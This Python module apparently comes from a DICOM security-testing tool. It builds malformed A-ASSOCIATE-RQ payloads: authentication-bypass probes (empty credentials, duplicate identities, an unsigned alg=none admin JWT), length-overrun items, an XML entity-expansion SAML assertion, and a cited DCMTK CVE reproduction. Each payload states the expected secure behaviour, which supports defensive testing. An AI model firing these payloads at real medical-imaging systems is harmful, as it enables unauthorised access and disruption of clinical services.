# SPDX-License-Identifier: GPL-2.0-only
from ._common import *

from ._negotiation import USER_IDENTITY_JWT, USER_IDENTITY_KERBEROS, USER_IDENTITY_SAML, USER_IDENTITY_USERNAME, USER_IDENTITY_USERNAME_PASSCODE, _ITEM_ASYNC_OPERATIONS_WINDOW, _ITEM_MAX_LENGTH, _ITEM_ROLE_SELECTION, _ITEM_SOP_EXTENDED_NEGOTIATION, _ITEM_USER_IDENTITY_RQ, _negotiation_metadata, _negotiation_rq, _user_identity_bytes

class NegotiationAttacks:
    """
    A-ASSOCIATE User Information sub-item abuse (PS3.7 Annex D.3.3).

    Association negotiation is parsed *before* any DIMSE service runs and
    before most access control, so a defect here is reachable by an
    unauthenticated peer that never completes an association. User Identity
    Negotiation is the notable one: many deployments treat it as the
    authentication boundary, and types 3-5 hand attacker-controlled bytes to
    a Kerberos, XML, or JWT parser.

    Every payload is a single complete A-ASSOCIATE-RQ; deliver with
    ``deliver.send_pdu``. The mandatory user-information items stay valid so a
    rejection is attributable to the sub-item under test.
    """

    # -------------------------------------------------------------------------
    # User Identity Negotiation (0x58) - the authentication surface
    # -------------------------------------------------------------------------

    @staticmethod
    def user_identity_empty_credentials() -> AttackResult:
        """Username+passcode identity with both fields empty."""
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_USERNAME_PASSCODE, b'', b''))
        return AttackResult(
            name='negotiation_user_identity_empty_credentials',
            category='negotiation',
            payload=payload,
            description='User Identity type 2 (username+passcode) with both fields empty',
            expected_behavior='Target must not treat empty credentials as an '
                              'authenticated identity',
            metadata=_negotiation_metadata(
                'user-identity-authentication', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_USERNAME_PASSCODE,
                bug_class='authentication-bypass'),
        )

    @staticmethod
    def user_identity_primary_length_lie() -> AttackResult:
        """Primary field length declares far more than the bytes that follow."""
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_USERNAME, b'admin', declared_primary_len=0xFFFF))
        return AttackResult(
            name='negotiation_user_identity_primary_length_lie',
            category='negotiation',
            payload=payload,
            description='User Identity primary field declares 65535 bytes, 5 present',
            expected_behavior='Target must bound the declared length by the '
                              'remaining sub-item bytes before reading',
            metadata=_negotiation_metadata(
                'user-identity-length-handling', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_USERNAME,
                declared_length=0xFFFF, actual_length=5,
                bug_class='length-vs-content-mismatch'),
        )

    @staticmethod
    def user_identity_secondary_length_lie() -> AttackResult:
        """Secondary (passcode) field length overruns the sub-item."""
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_USERNAME_PASSCODE, b'admin', b'pw',
            declared_secondary_len=0x7FFF))
        return AttackResult(
            name='negotiation_user_identity_secondary_length_lie',
            category='negotiation',
            payload=payload,
            description='User Identity passcode field declares 32767 bytes, 2 present',
            expected_behavior='Target must bound the passcode read by the '
                              'sub-item length',
            metadata=_negotiation_metadata(
                'user-identity-length-handling', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_USERNAME_PASSCODE,
                declared_length=0x7FFF, actual_length=2,
                bug_class='length-vs-content-mismatch'),
        )

    @staticmethod
    def user_identity_oversized_username(size: int = 8192) -> AttackResult:
        """Username far longer than any deployment expects."""
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_USERNAME, b'A' * size))
        return AttackResult(
            name='negotiation_user_identity_oversized_username',
            category='negotiation',
            payload=payload,
            description=f'User Identity username of {size} bytes',
            expected_behavior='Target should reject or bound an oversized '
                              'identity without a fixed-size copy',
            metadata=_negotiation_metadata(
                'user-identity-length-handling', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_USERNAME, size=size,
                bug_class='unbounded-copy'),
        )

    @staticmethod
    def user_identity_undefined_type(identity_type: int = 0xFF) -> AttackResult:
        """Identity type outside the values PS3.7 D.3.3.7.1 defines."""
        payload = _negotiation_rq(_user_identity_bytes(identity_type, b'probe'))
        return AttackResult(
            name='negotiation_user_identity_undefined_type',
            category='negotiation',
            payload=payload,
            description=f'User Identity type {identity_type:#x} is not defined in PS3.7',
            expected_behavior='Target should reject an unknown identity type '
                              'rather than dispatch on it',
            metadata=_negotiation_metadata(
                'user-identity-type-dispatch', _ITEM_USER_IDENTITY_RQ,
                identity_type=identity_type, bug_class='unvalidated-type-dispatch'),
        )

    @staticmethod
    def user_identity_kerberos_garbage() -> AttackResult:
        """Kerberos identity type carrying bytes that are not a service ticket."""
        ticket = b'\x6e\x82\xff\xff' + b'\x00\x01\x02\x03' * 32
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_KERBEROS, ticket))
        return AttackResult(
            name='negotiation_user_identity_kerberos_garbage',
            category='negotiation',
            payload=payload,
            description='User Identity type 3 with a malformed Kerberos service ticket '
                        '(ASN.1 tag with an oversized length)',
            expected_behavior='Ticket parsing must fail closed without reading '
                              'past the supplied bytes',
            metadata=_negotiation_metadata(
                'user-identity-ticket-parser', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_KERBEROS,
                bug_class='asn1-length-handling'),
        )

    @staticmethod
    def user_identity_saml_entity_expansion() -> AttackResult:
        """SAML identity whose assertion is an XML entity-expansion document.

        Type 4 feeds attacker bytes straight to an XML parser. This is the
        classic reachability probe for a parser left with entity resolution
        enabled; the entity here is internal and inert.
        """
        assertion = (
            b'<?xml version="1.0"?>'
            b'<!DOCTYPE Assertion ['
            b'<!ENTITY a "AAAAAAAAAA">'
            b'<!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">'
            b'<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">'
            b']>'
            b'<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion">&c;</Assertion>'
        )
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_SAML, assertion))
        return AttackResult(
            name='negotiation_user_identity_saml_entity_expansion',
            category='negotiation',
            payload=payload,
            description='User Identity type 4 with a SAML assertion declaring '
                        'nested internal XML entities',
            expected_behavior='XML parsing must run with entity expansion and '
                              'external entity resolution disabled',
            metadata=_negotiation_metadata(
                'user-identity-xml-parser', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_SAML,
                bug_class='xml-entity-expansion',
                expansion_factor=1000),
        )

    @staticmethod
    def user_identity_jwt_alg_none() -> AttackResult:
        """JWT identity with alg=none and no signature segment."""
        header = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').rstrip(b'=')
        claims = base64.urlsafe_b64encode(
            b'{"sub":"c-scare","iss":"c-scare","admin":true}').rstrip(b'=')
        token = header + b'.' + claims + b'.'
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_JWT, token))
        return AttackResult(
            name='negotiation_user_identity_jwt_alg_none',
            category='negotiation',
            payload=payload,
            description='User Identity type 5 with an unsigned alg=none JWT',
            expected_behavior='Target must reject alg=none and require a '
                              'verified signature before accepting the identity',
            metadata=_negotiation_metadata(
                'user-identity-jwt-verification', _ITEM_USER_IDENTITY_RQ,
                identity_type=USER_IDENTITY_JWT,
                bug_class='signature-verification-bypass'),
        )

    # -------------------------------------------------------------------------
    # Extended negotiation, role selection, async window
    # -------------------------------------------------------------------------

    @staticmethod
    def extended_negotiation_oversized_app_info(size: int = 4096) -> AttackResult:
        """SOP Class Extended Negotiation with oversized application information."""
        sop = CT_IMAGE_STORAGE_SOP_CLASS_UID.encode('ascii')
        body = struct.pack('!H', len(sop)) + sop + b'\xFF' * size
        payload = _negotiation_rq(raw_item(_ITEM_SOP_EXTENDED_NEGOTIATION, body))
        return AttackResult(
            name='negotiation_extended_oversized_app_info',
            category='negotiation',
            payload=payload,
            description=f'SOP Class Extended Negotiation with {size} bytes of '
                        'service-class application information',
            expected_behavior='Target should bound the application-information '
                              'field against the sub-item length',
            metadata=_negotiation_metadata(
                'extended-negotiation', _ITEM_SOP_EXTENDED_NEGOTIATION,
                size=size, bug_class='unbounded-copy'),
        )

    @staticmethod
    def extended_negotiation_uid_length_overrun() -> AttackResult:
        """Extended negotiation SOP Class UID length overruns the sub-item."""
        sop = CT_IMAGE_STORAGE_SOP_CLASS_UID.encode('ascii')
        body = struct.pack('!H', 0xFFFF) + sop + b'\x01'
        payload = _negotiation_rq(raw_item(_ITEM_SOP_EXTENDED_NEGOTIATION, body))
        return AttackResult(
            name='negotiation_extended_uid_length_overrun',
            category='negotiation',
            payload=payload,
            description='SOP Class Extended Negotiation UID length declares 65535 '
                        f'bytes, {len(sop)} present',
            expected_behavior='Target must clamp the UID length to the sub-item '
                              'before slicing',
            metadata=_negotiation_metadata(
                'extended-negotiation', _ITEM_SOP_EXTENDED_NEGOTIATION,
                declared_length=0xFFFF, actual_length=len(sop),
                bug_class='length-vs-content-mismatch'),
        )

    @staticmethod
    def role_selection_unnegotiated_sop_class() -> AttackResult:
        """Role selection naming a SOP class no presentation context offered."""
        sop = MR_IMAGE_STORAGE_SOP_CLASS_UID.encode('ascii')
        body = struct.pack('!H', len(sop)) + sop + b'\x01\x01'
        payload = _negotiation_rq(
            raw_item(_ITEM_ROLE_SELECTION, body),
            abstract_syntax=CT_IMAGE_STORAGE_SOP_CLASS_UID)
        return AttackResult(
            name='negotiation_role_selection_unnegotiated_sop_class',
            category='negotiation',
            payload=payload,
            description='SCP/SCU Role Selection references a SOP class absent '
                        'from every presentation context',
            expected_behavior='Target should ignore or reject role selection for '
                              'an unoffered abstract syntax, not index on it',
            metadata=_negotiation_metadata(
                'role-selection', _ITEM_ROLE_SELECTION,
                bug_class='unmatched-lookup'),
        )

    @staticmethod
    def role_selection_both_roles_set() -> AttackResult:
        """Role selection claiming both SCU and SCP roles for one SOP class."""
        sop = CT_IMAGE_STORAGE_SOP_CLASS_UID.encode('ascii')
        body = struct.pack('!H', len(sop)) + sop + b'\x01\x01'
        payload = _negotiation_rq(raw_item(_ITEM_ROLE_SELECTION, body))
        return AttackResult(
            name='negotiation_role_selection_both_roles_set',
            category='negotiation',
            payload=payload,
            description='SCP/SCU Role Selection sets both SCU and SCP roles, '
                        'inviting the target to act as SCP on its own request',
            expected_behavior='Target should resolve roles to a single supported '
                              'direction before any data transfer',
            metadata=_negotiation_metadata(
                'role-selection', _ITEM_ROLE_SELECTION,
                bug_class='role-confusion'),
        )

    @staticmethod
    def async_window_zero_operations() -> AttackResult:
        """Asynchronous Operations Window advertising a zero-sized window."""
        body = struct.pack('!HH', 0, 0)
        payload = _negotiation_rq(raw_item(_ITEM_ASYNC_OPERATIONS_WINDOW, body))
        return AttackResult(
            name='negotiation_async_window_zero_operations',
            category='negotiation',
            payload=payload,
            description='Asynchronous Operations Window invokes 0 and performs 0',
            expected_behavior='Target should clamp to at least one outstanding '
                              'operation rather than deadlock or divide by the window',
            metadata=_negotiation_metadata(
                'async-operations-window', _ITEM_ASYNC_OPERATIONS_WINDOW,
                bug_class='zero-window-deadlock'),
        )

    @staticmethod
    def duplicate_user_identity_items() -> AttackResult:
        """Two User Identity sub-items in one A-ASSOCIATE-RQ.

        PS3.7 D.3.3.7 allows one. Which one a target binds decides whose
        identity the association runs as, so a target that keeps the first for
        authorization but the last for logging is auditing the wrong principal.

        Targeted reproduction of CVE-2026-125131 (CVSS 4.0 6.9): duplicate
        User-Identity sub-items in a single A-ASSOCIATE-RQ cause a pre-
        association memory leak in DCMTK's association-request handling.
        """
        first = _user_identity_bytes(USER_IDENTITY_USERNAME, b'lowpriv')
        second = _user_identity_bytes(USER_IDENTITY_USERNAME, b'admin')
        payload = _negotiation_rq(first + second)
        return AttackResult(
            name='negotiation_duplicate_user_identity_items',
            category='negotiation',
            payload=payload,
            description='A-ASSOCIATE-RQ carries two User Identity sub-items '
                        "('lowpriv' then 'admin')",
            expected_behavior='Target should reject a duplicated User Identity '
                              'item; authorization and audit must never bind '
                              'different ones',
            metadata=_negotiation_metadata(
                'user-identity-duplication', _ITEM_USER_IDENTITY_RQ,
                identities=['lowpriv', 'admin'],
                cve='CVE-2026-125131', product='DCMTK',
                bug_class='memory-leak',
                target_func='DcmAssociationConfiguration / ASC_Association '
                            'request parsing'),
        )

    @staticmethod
    def user_information_item_length_overrun() -> AttackResult:
        """A user-information sub-item whose length runs past the PDU."""
        body = struct.pack('!I', 16384)
        oversized = bytes([_ITEM_MAX_LENGTH, 0]) + struct.pack('!H', 0xFFFF) + body
        payload = _negotiation_rq(oversized)
        return AttackResult(
            name='negotiation_user_information_item_length_overrun',
            category='negotiation',
            payload=payload,
            description='Maximum Length sub-item declares 65535 bytes inside a '
                        'PDU that is far shorter',
            expected_behavior='Sub-item walking must stop at the PDU boundary',
            metadata=_negotiation_metadata(
                'user-information-item-walk', _ITEM_MAX_LENGTH,
                declared_length=0xFFFF, actual_length=len(body),
                bug_class='item-walk-overrun'),
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every association-negotiation attack payload."""
        yield cls.user_identity_empty_credentials()
        yield cls.user_identity_primary_length_lie()
        yield cls.user_identity_secondary_length_lie()
        yield cls.user_identity_oversized_username()
        yield cls.user_identity_undefined_type()
        yield cls.user_identity_kerberos_garbage()
        yield cls.user_identity_saml_entity_expansion()
        yield cls.user_identity_jwt_alg_none()
        yield cls.duplicate_user_identity_items()
        yield cls.extended_negotiation_oversized_app_info()
        yield cls.extended_negotiation_uid_length_overrun()
        yield cls.role_selection_unnegotiated_sop_class()
        yield cls.role_selection_both_roles_set()
        yield cls.async_window_zero_operations()
        yield cls.user_information_item_length_overrun()
